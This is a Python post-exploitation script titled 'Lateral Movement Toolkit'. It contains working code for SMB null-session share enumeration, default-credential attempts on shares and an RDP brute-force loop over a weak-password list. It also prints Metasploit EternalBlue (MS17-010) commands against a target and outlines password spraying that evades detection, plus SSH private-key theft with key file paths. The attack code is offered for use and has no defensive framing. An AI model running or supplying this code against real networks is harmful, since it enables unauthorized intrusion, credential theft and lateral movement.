#!/usr/bin/env python3
"""
Lateral Movement Toolkit for Post-Exploitation
Features:
- SMB enumeration
- RDP brute force
- SSH key extraction
- Credential harvesting
- Service exploitation
"""
import socket
import paramiko
import smbclient
import subprocess
import xmlrpc.client
import getpass
import os
from datetime import datetime

class LateralMover:
    def __init__(self):
        self.discovered_hosts = []
        self.credentials_found = []
    
    def smb_enumeration(self, target_ip):
        print(f"[*] Enumerating SMB shares on {target_ip}")
        
        shares = []
        
        try:
            # Try null session first
            with smbclient.SambaClient(server=target_ip, share='IPC$', username='', password='') as client:
                shares_list = client.list_shares()
                
                for share in shares_list:
                    if share['type'] in ['DISK', 'PRINT']:
                        shares.append({
                            'name': share['name'],
                            'type': share['type'],
                            'comment': share['comment']
                        })
            
            print(f"[+] Found {len(shares)} SMB shares")
            
            # Try to access each share with common credentials
            common_creds = [
                ('administrator', ''),
                ('admin', 'admin'),
                ('guest', ''),
                ('', '')
            ]
            
            for share_info in shares:
                share_name = share_info['name']
                for user, password in common_creds:
                    try:
                        with smbclient.SambaClient(server=target_ip, share=share_name, 
                                                  username=user, password=password) as client:
                            files = client.listdir('.')
                            print(f"[+] Access to {share_name} with {user}:{password}")
                            break
                    except:
                        continue
            
            return shares
            
        except Exception as e:
            print(f"[-] SMB enumeration failed: {e}")
            return []
    
    def rdp_bruteforce(self, target_ip, username_list=None, password_list=None):
        print(f"[*] Attempting RDP brute force on {target_ip}")
        
        if not username_list:
            username_list = ['administrator', 'admin', 'user', 'test']
        
        if not password_list:
            password_list = ['password', '123456', 'admin', 'Password123', '']
        
        for username in username_list:
            for password in password_list:
                try:
                    # Try using xfreerdp or rdesktop
                    cmd = [
                        'xfreerdp',
                        '/v:' + target_ip,
                        '/u:' + username,
                        '/p:' + password,
                        '/cert-ignore',
                        '+auth-only'
                    ]
                    
                    result = subprocess.run(cmd, capture_output=True, timeout=10)
                    
                    if result.returncode == 0:
                        print(f"[+] RDP credentials found: {username}:{password}")
                        self.credentials_found.append({
                            'service': 'RDP',
                            'target': target_ip,
                            'username': username,
                            'password': password,
                            'timestamp': datetime.now().isoformat()
                        })
                        return username, password
                
                except subprocess.TimeoutExpired:
                    continue
        
        print("[-] No RDP credentials found")
        return None
    
    def ssh_key_extraction(self, target_ip):
        print(f"[*] Attempting SSH key extraction from {target_ip}")
        
        # Common SSH key locations
        key_locations = [
            '/root/.ssh/id_rsa',
            '/root/.ssh/id_dsa',
            '/home/*/.ssh/id_rsa',
            '/home/*/.ssh/id_dsa',
            '/etc/ssh/ssh_host_rsa_key',
            '/etc/ssh/ssh_host_dsa_key'
        ]
        
        extracted_keys = []
        
        # This would typically be done after gaining shell access
        # For demonstration, we'll show the methodology
        
        print("[*] SSH key extraction methodology:")
        print("    1. Gain shell access to target")
        print("    2. Check for SSH keys in common locations")
        print("    3. Extract private keys")
        print("    4. Use keys to move laterally")
        
        return extracted_keys
    
    def exploit_ms17_010(self, target_ip):
        print(f"[*] Checking for MS17-010 vulnerability on {target_ip}")
        
        try:
            # Check if port 445 is open
            sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            sock.settimeout(3)
            result = sock.connect_ex((target_ip, 445))
            
            if result == 0:
                print("[+] Port 445 open - potential MS17-010 target")
                
                # Use Metasploit or EternalBlue exploit
                print("[*] To exploit:")
                print("    msfconsole")
                print("    use exploit/windows/smb/ms17_010_eternalblue")
                print(f"    set RHOSTS {target_ip}")
                print("    run")
                
                return True
        
        except:
            pass
        
        return False
    
    def password_spraying(self, target_domain, users_file=None, passwords_file=None):
        print(f"[*] Performing password spraying attack on {target_domain}")
        
        # This is a demonstration of methodology
        print("[*] Password spraying methodology:")
        print("    1. Gather valid usernames (from LDAP, emails, etc.)")
        print("    2. Select common passwords (SeasonYear123!, CompanyName2024)")
        print("    3. Try each password against all users (avoid lockouts)")
        print("    4. Use timing to avoid detection")
        
        return []

def main():
    print("=== Lateral Movement Toolkit ===")
    print("1. SMB Share Enumeration")
    print("2. RDP Brute Force")
    print("3. SSH Key Extraction")
    print("4. MS17-010 Check")
    print("5. Password Spraying")
    
    mover = LateralMover()
    
    choice = input("\nSelect option (1-5): ").strip()
    target = input("Target IP/Domain: ").strip()
    
    if choice == "1":
        shares = mover.smb_enumeration(target)
        
        for share in shares:
            print(f"  {share['name']} ({share['type']}) - {share['comment']}")
    
    elif choice == "2":
        creds = mover.rdp_bruteforce(target)
        
        if creds:
            username, password = creds
            print(f"[+] Success! Use: rdesktop -u {username} -p {password} {target}")
    
    elif choice == "3":
        keys = mover.ssh_key_extraction(target)
    
    elif choice == "4":
        vulnerable = mover.exploit_ms17_010(target)
        
        if vulnerable:
            print("[!] Target may be vulnerable to EternalBlue!")
    
    elif choice == "5":
        mover.password_spraying(target)

if __name__ == "__main__":
    main()
